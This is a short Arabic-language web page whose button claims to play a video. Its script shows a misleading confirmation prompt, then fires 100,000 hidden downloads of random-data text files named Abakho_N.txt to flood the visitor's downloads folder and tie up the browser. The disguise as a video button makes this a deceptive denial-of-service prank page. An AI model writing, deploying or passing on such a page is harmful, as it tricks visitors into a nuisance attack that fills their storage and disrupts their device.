
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<meta charset="UTF-8">
<title>Abakho 🐞</title>
<style>
body {
  background:#101820;
  display:grid;
  place-items:center;
  height:90vh;
}
button {
  background:#26945b;
  color:white;
  border:0;
  border-radius:15px;
  padding:20px 45px;
  font-size:22px;
}
</style>

<button id="start">⬇ شاهد الفيديو 🐞</button>
<p id="status"></p>

<script>
document.getElementById("start").onclick = async function() {
  const status = document.getElementById("status");

  const allowed = confirm("هل تريد السماح بالفيديو؟");
  if (!allowed) {
    status.textContent = "تم إلغاء العملية.";
    return;
  }

  const sizes = [1024, 10240, 102400, 512000, 1048576];
  const perSize = 20000;
  const total = sizes.length * perSize;
  let count = 0;

  const a = document.createElement("a");
  a.style.display = "none";
  document.body.appendChild(a);

  for (let size of sizes) {
    for (let i = 0; i < perSize; i++) {
      const data = crypto.getRandomValues(new Uint8Array(1024));
      const blob = new Blob([data], {type:"text/plain"});
      const url = URL.createObjectURL(blob);
      a.href = url;
      a.download = `Abakho_${++count}.txt`;
      a.click();
      URL.revokeObjectURL(url);
      status.textContent = `تم بدء ${count} من ${total}`;
    }
  }

  status.textContent = "انتهت العملية.";
  document.body.removeChild(a);
};
</script>
</html>
